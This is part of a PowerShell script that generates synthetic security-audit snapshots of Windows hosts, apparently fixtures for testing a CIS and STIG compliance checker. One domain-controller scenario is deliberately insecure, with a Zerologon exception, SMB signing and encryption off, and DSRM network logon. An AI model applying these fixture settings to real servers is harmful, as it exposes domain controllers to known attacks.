        $s.securityPolicy.privilegeRights.SeMachineAccountPrivilege = @('S-1-5-11')
        # A Zerologon exception kept for an old appliance, Server Operators allowed to schedule tasks,
        # and the shutdown button on the logon screen.
        $s.hardening.netlogon.vulnerableChannelAllowListPresent = $true; $s.hardening.netlogon.refusePasswordChange = 1
        # The DSRM administrator may log on over the network.
        $s.hardening.dsrmAdminLogonBehavior = 2
        $s.hardening.serverLogon.submitControl = 1; $s.hardening.serverLogon.shutdownWithoutLogon = 1
        # CIS Windows Server settings that Windows 11 does not have, all left at the Windows default.
        $s.hardening.serverSmb = [ordered]@{ minSmb2Dialect = $null; clientRequireEncryption = $null }
        $s.hardening.defenderPolicy = [ordered]@{ hideExclusionsFromLocalUsers = $null; quickScanIncludeExclusions = 0 }
        $s.hardening.terminalServicesPolicy = [ordered]@{ perSessionTempDir = 0; singleSessionPerUser = $null }
        $s.hardening.serverPolicy = [ordered]@{ disableMotwInsecureCopy = 1; ipv6DefaultDnsDisabled = 0; ieFeedBasicAuthInClear = 1; ldapClientConfidentiality = 0; samNgcRocaValidation = $null; auditNtlmInDomain = $null; appInstaller = [ordered]@{ localArchiveMalwareScanOverride = 1; bypassCertPinningForStore = $null; commandLineInterfaces = 1 } }
        $s.network.smbServerSigningRequired = $false
        # SYSVOL and NETLOGON travel unencrypted.
        $s.network.smbServerEncryptData = $false
        $s.localAccounts.users = @([ordered]@{ name = 'Administrator'; sid = "$domainSid-500"; enabled = $true; passwordRequired = $true; passwordExpires = $true; lastLogonUtc = '2026-09-30T09:00:00Z'; passwordLastSetUtc = '2026-08-01T09:00:00Z' })
        $s.localAccounts.administrators = @([ordered]@{ path = 'CORP/Administrator'; sid = "$domainSid-500"; class = 'User' }, [ordered]@{ path = 'CORP/Domain Admins'; sid = "$domainSid-512"; class = 'Group' })
        $s.audit.subcategories = @($allAudit | ForEach-Object { $v = if ($_[1] -like 'Kerberos*' -or $_[1] -eq 'Directory Service Changes') { 0 } else { 3 }; Audit $_[0] $v $_[1] })
    }
    'dc2016' {
        # A Server 2016 domain controller, otherwise at the compliant baseline: it exercises the
        # Server 2016 CIS numbering and the Windows Server 2016 DISA STIG (two rules not configured).
        $s.host.os.caption = 'Microsoft Windows Server 2016 Standard'
        $s.host.os.version = '10.0.14393'; $s.host.os.build = 14393; $s.host.os.ubr = 7513; $s.host.os.displayVersion = '1607'; $s.host.os.productType = 2
        $s.stig = Get-StigSection (Remove-StigValues $stigMachine 'srv2016dc' 2) $stigUser ([ordered]@{ edge = $false; chrome = $false; firefox = $false; office = $false }) 'srv2016dc'
        $s.localAccounts.users = @([ordered]@{ name = 'Administrator'; sid = "$domainSid-500"; enabled = $true; passwordRequired = $true; passwordExpires = $true; lastLogonUtc = '2026-09-30T09:00:00Z'; passwordLastSetUtc = '2026-08-01T09:00:00Z' })
        $s.localAccounts.administrators = @([ordered]@{ path = 'CORP/Administrator'; sid = "$domainSid-500"; class = 'User' }, [ordered]@{ path = 'CORP/Domain Admins'; sid = "$domainSid-512"; class = 'Group' })
        $s.audit.subcategories = @($allAudit | ForEach-Object { $v = if ($_[1] -like 'Kerberos*' -or $_[1] -eq 'Directory Service Changes') { 0 } else { 3 }; Audit $_[0] $v $_[1] })
    }
    'srv2025' {
        # A Server 2025 member server at the compliant baseline, to exercise the Windows Server 2025
        # DISA STIG (two rules not configured). Build 26100 is shared with Windows 11 24H2, so the
        # server product type disambiguates it.
        $s.host.os.caption = 'Microsoft Windows Server 2025 Standard'
        $s.host.os.version = '10.0.26100'; $s.host.os.build = 26100; $s.host.os.ubr = 1742; $s.host.os.displayVersion = '24H2'; $s.host.os.editionId = 'ServerStandard'; $s.host.os.productType = 3
        # Brave installed: the Chrome STIG values under Brave's key but the first, wallet and Rewards off, Tor not set.
        $braveVals = @($stigMachine | Where-Object { $_.p -eq 'chrome' } | Select-Object -Skip 1 | ForEach-Object { [ordered]@{ k = ($_.k -replace '^Software\\Policies\\Google\\Chrome', 'Software\Policies\BraveSoftware\Brave'); n = $_.n; v = $_.v; p = 'brave' } })
        $braveVals += @([ordered]@{ k = 'Software\Policies\BraveSoftware\Brave'; n = 'BraveWalletDisabled'; v = 1; p = 'brave' }, [ordered]@{ k = 'Software\Policies\BraveSoftware\Brave'; n = 'BraveRewardsDisabled'; v = 1; p = 'brave' })
        # Acrobat Reader installed too, with two of its STIG values not configured.
        $s.stig = Get-StigSection (@(Remove-StigValues (Remove-StigValues $stigMachine 'srv2025ms' 2) 'adobereader' 2) + $braveVals) $stigUser ([ordered]@{ edge = $false; chrome = $false; firefox = $false; office = $false; brave = $true; adobereader = $true }) 'srv2025ms'
    }
    'partial' {
        $s.meta.collectedBy = 'CORP\jdoe'; $s.meta.runningAsSystem = $false; $s.meta.runningAsAdmin = $false
        $s.meta.options.skipAcl = $true
        $s.meta.sectionsCollected = @('host', 'patches', 'defender', 'boot', 'credentialProtection', 'network', 'remoteAccess', 'localAccounts', 'laps', 'uac', 'powershell', 'hardening', 'stig', 'software', 'appx', 'services', 'scheduledTasks', 'autoruns', 'credentialExposure', 'persistence', 'certificates', 'wifi', 'browserExtensions')
        $s.meta.collectionErrors = @(
            [ordered]@{ section = 'defender.exclusions'; message = 'exclusions not readable (administrator or SYSTEM needed)' },
            [ordered]@{ section = 'bitlocker'; message = 'BitLocker status not readable: Access is denied' },
            [ordered]@{ section = 'audit'; message = 'auditpol failed (1314, administrator or SYSTEM needed)' },
            [ordered]@{ section = 'localAccounts.administrators'; message = 'Access is denied' },
            [ordered]@{ section = 'securityPolicy'; message = 'secedit failed (1, administrator or SYSTEM needed): Access is denied' })
        $s.host.os = [ordered]@{ caption = 'Microsoft Windows 11 Enterprise'; version = '10.0.26100'; build = 26100; ubr = 6584; displayVersion = '24H2'; editionId = 'Enterprise'; productType = 1; architecture = '64-bit'; installDateUtc = '2025-01-10T09:00:00Z'; lastBootUtc = '2026-09-28T07:00:00Z' }
        $s.defender = [ordered]@{ present = $true; amRunningMode = 'Passive Mode'; amServiceEnabled = $true; antivirusEnabled = $false; realTimeProtectionEnabled = $false; behaviorMonitorEnabled = $false; ioavProtectionEnabled = $false; isTamperProtected = $false; signatureUpdatedUtc = '2026-07-01T00:00:00Z'; exclusionsReadable = $false; exclusionPaths = @(); exclusionExtensions = @(); exclusionProcesses = @(); asrRules = @(); puaProtection = 0; networkProtection = 0; controlledFolderAccess = 0 }
        $s.stig = Get-StigSection $stigMachine $stigUser ([ordered]@{ edge = $true; chrome = $true; firefox = $true; office = $true }) 'win11'
        $s.bitlocker = $null
        $s.audit = $null
        $s.securityPolicy = $null
        $s.credentialProtection.credentialGuardRunning = $null
        $s.credentialProtection.cachedLogonsCount = '4'
        # Windows 11 24H2 with the classic Admin Approval Mode.
        $s.hardening.uacAdminApprovalType = 1
        $s.localAccounts.administrators = @()
        $s.localAccounts.administratorsReadable = $false
    }
}

$json = $s | ConvertTo-Json -Depth 10
$json = [regex]::Replace($json, '(?<=[^\\]"):\s*\{\s*\}', ': []')
$dir = Split-Path -Path $OutFile -Parent
if ($dir -and -not (Test-Path -LiteralPath $dir)) { New-Item -ItemType Directory -Path $dir -Force | Out-Null }
[System.IO.File]::WriteAllText([System.IO.Path]::GetFullPath($OutFile), $json, (New-Object System.Text.UTF8Encoding($false)))
Write-Host "Wrote $Scenario snapshot ($name) to $OutFile"
